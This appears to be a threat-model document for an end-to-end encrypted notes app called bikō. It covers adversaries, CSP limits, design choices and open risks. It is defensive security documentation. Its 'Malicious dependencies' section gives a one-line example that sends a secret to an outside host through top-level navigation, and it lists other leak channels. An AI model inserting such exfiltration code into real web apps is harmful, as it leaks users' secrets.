# Threat model

What bikō protects, from whom, and where the edges are. PLAN §6 is the summary; this is the reasoning.

## Assets

1. **Note content:** text, titles, folder and space names, the shape of the tree, attachments and their names, history.
2. **Keys:** the account key, identity keys, space keys, file keys.
3. **The password,** which unlocks all of the above.
4. **Integrity:** that what a device shows is what an authorised member wrote, in a version that really existed.

## Adversaries

| Adversary | Capabilities | Protected? |
| --- | --- | --- |
| Curious server operator | Reads the database, the blob folder and every request | **Yes.** It sees random IDs, sizes rounded to buckets, timing, usernames, roles. Everything else is sealed before it leaves a device (verified by the plaintext canary tests). |
| Thief of the data folder or a backup | Offline copy of `biko.db`, `blobs/`, `server-setup.key` | **Yes,** down to the password. Each guess costs a full OPAQUE login with Argon2id at 128 MiB (.agents/docs/decisions/login-cost.md), and without `server-setup.key` the record can't be attacked at all. A weak password is still a weak password, unless the account has a Secret Key (envelope.md §4.1): then every guess also needs 128 random bits the server never sees. |
| Thief of a Mac that keeps its notes on itself | Its disk: the app's server folder (.agents/docs/decisions/embedded.md) and its cache | **The same as a thief of the data folder,** because the folder is one: the OPAQUE record, `server-setup.key` and the wrapped account key, open to offline guessing through Argon2id. FileVault keeps the disk sealed, and a Secret Key makes guessing hopeless; the Mac keeps it in the login keychain, which the Mac's password protects. |
| Network attacker | Reads and changes traffic | **Yes.** TLS at the reverse proxy, and content is sealed anyway. |
| Malicious server (data) | Reorders, swaps, replays, drops or rolls back sealed objects | **Swaps and reorders:** detected; associated data binds each object to its space, log, position, epoch and kind, and blobs are checked against their BLAKE3 ID before opening. **Rollback:** detected and warned about (§8.5); the device keeps its state and stops sending. **Withholding:** not prevented (availability is out of scope). |
| Malicious server (keys) | Substitutes public keys when you share a space, or hands members a space key of its own | **Detected by people:** safety codes, compared in person, show a substituted key; keys seen first are pinned, and sharing or rotating to keys that differ from the pins is refused. **Prevented:** a space key is used only if the space's pinned owner signed it (envelope.md §8.4), so a key the server made up is ignored. |
| Holder of a stolen session token | Calls the API as the account | Can read and write sealed data the session can (it can't decrypt it), and sign that session out. **Can't** change the password: that takes a fresh password proof on the session. |
| Removed member | Kept their copy and their keys | They keep what they synced. Removal rotates the space key, so later writes are sealed under an epoch they don't have. |
| Malicious member | Writes as a member | Can write and see what the role allows. Can't make an edit look like another member's: entries are signed (envelope.md §8.6), and one that claims someone else shows as unverified. |
| Malicious server (authorship) | Re-attributes an entry to another member | **Detected:** the signature doesn't verify under the claimed author's pinned key, so history marks the edit unverified. |

## Out of scope

- **A device compromised while unlocked:** keys are in its memory.
- **Malicious code in the web app** from a compromised source. A browser runs whatever it's served, so the web app is only as trustworthy as where it comes from: see "Who serves the web app" below. The signed Mac app doesn't load code from anywhere, but it isn't sandboxed, so its dependencies run with your user's rights.
- **Availability:** the server can refuse service or withhold recent edits.
- **Traffic analysis** beyond padding: an observer learns when you're active and roughly how much you write.
- **Username enumeration through signup:** `signup/start` must say a name is taken. Login doesn't leak it: unknown names get a fake OPAQUE response, identical in shape and stable per name.

## Who serves the web app

bikō can be deployed two ways (.agents/docs/deploy.md).

**One box:** biko-server serves the web app. Whoever controls the running server controls the code your browser runs, and through it your password and keys. End-to-end encryption still defeats anyone who can only *read* the server: the data folder or a backup. The web build is compiled into the binary, so changing it takes control of the process. The published build hash (reproducible-builds.md) lets an honest operator show what they run. A compromised server reports whatever it likes, so the hash is no defence against one.

**Split:** the web app is a static deployment on Cloudflare Pages, and the server runs elsewhere with `--web-origin`. The server can't change the code, so taking it over yields what it always held: sealed data, metadata and availability. The code host takes the server's place as the thing to trust: Cloudflare, the Pages account, DNS for the web app's domain, and the deploy job. The server's box must hold no credential for any of them.

**Malicious dependencies.** In the split deployment, the deploy job writes the Content Security Policy itself, after the build. The build and its dependencies never see the deploy token. So code that arrives through a dependency can't loosen the policy, and the policy lets the page connect only to itself and the API. Such code would need the server as well, except through channels a CSP doesn't govern:

- **Top-level navigation** (`location.href = "https://elsewhere/?" + secret`). No CSP directive restricts it. It's visible, because the page leaves, but it isn't prevented. This is the main hole.
- **WebRTC.** STUN and TURN traffic isn't covered by `connect-src` in current browsers.
- **DNS prefetch.** `<link rel=dns-prefetch>` can leak through DNS lookups in some browsers. `X-DNS-Prefetch-Control: off` is sent but not relied on.
- **The API itself.** With `--open-signup`, or on a server shared with others, such code can push data into an account its author controls. Even on a closed server it can leave data in your own account for whoever later reads the server's storage or a backup. Keep signup invite-only.
- **Browser extensions** that can read every site can read the page. Nothing the app does prevents it.

The browser tests fail on any CSP violation, in both deployments, so the policy can't drift unnoticed.

## Design notes

- **OPAQUE, not a password hash.** The server never receives the password or a function of it it could test offline without its own secret; login yields an export key the server never learns, which unwraps the account key.
- **No recovery.** There is no email and no recovery key, so the server and its operator can never reset access. A lost password loses the notes, and signup says so in plain words.
- **One envelope.** Every sealed object has the same header; its kind is only in the associated data, so the server can't tell a note entry from an index entry. The header itself is authenticated.
- **Padding.** Entries are padded to five buckets; blobs with Padmé (≤ 12% overhead) and a 1 KiB floor. The server enforces entry buckets.
- **Content-addressed blobs.** A blob's ID is BLAKE3 of its sealed bytes. The server verifies uploads; clients verify downloads before decrypting.
- **Local cache.** Records on a device are sealed under a key derived from the account key, with associated data naming the record, so a stolen browser profile or Mac disk without the password (or the Keychain item) reveals nothing. "Stay unlocked" trades this for convenience: the account key sits in IndexedDB wrapped by a non-extractable WebCrypto key (anyone who can run script in the page, or read the browser's key store, can use it). It's off by default.
- **Content Security Policy.** Style attributes are allowed (`style-src-attr 'unsafe-inline'`) because the editor sets them. CodeMirror injects a style element for its themes. The embedded app gives it a per-page nonce; a static host can't make one, so the split deployment allows style elements inline. Images load only from `self`, `blob:` and `data:`, fonts and `@import` only from `self`, and connections only to `self` and the API. So injected CSS can't send anything out either way.

## Residual risks to watch

- Argon2 parameters age; revisit them yearly.
- An internal review (2026-11-21) found, and these fixes closed: server-chosen space keys (now owner-signed), sharing and rotation ignoring pinned keys, a token alone changing the password, a missing settings space replaced with a fresh key, a crafted chunk length crashing clients, and device labels that could be swapped between sessions. It is not the external review stage 5 calls for.
- Still open, by design or for later:
  - A removed member who works with the server can keep writing under the old epoch they hold, and clients apply it (credited to them). Clients don't check an uploader's role either, so a viewer and the server together can write.
  - Snapshots aren't signed and Loro's per-operation peer IDs aren't authenticated: a member can write a snapshot or an update that misstates which peer wrote an operation, or leaves operations out, which can make devices that start from it differ from those that replayed the log.
  - Neither associated data nor signatures bind an entry's sequence number (the server assigns it after); the server can replay an entry at a later position, which the CRDT ignores but history shows twice.
  - Passwords aren't Unicode-normalised: the same password typed with different compositions on two systems won't match.
  - Some secrets (OPAQUE's export key on its way through the host, decrypted space keys, file keys) aren't wiped from memory; that falls under a device compromised while unlocked.
- `server-setup.key` is the server's crown jewel. `backup` copies it; protect backups like the live server.
- Authorship of edits by former members a device never pinned a key for rests on the server's member list when they're checked. Snapshots and presence aren't signed (envelope.md §8.6).
- The Secret Key is kept on each signed-in device; someone who can read a device's storage and knows the password can sign in elsewhere.
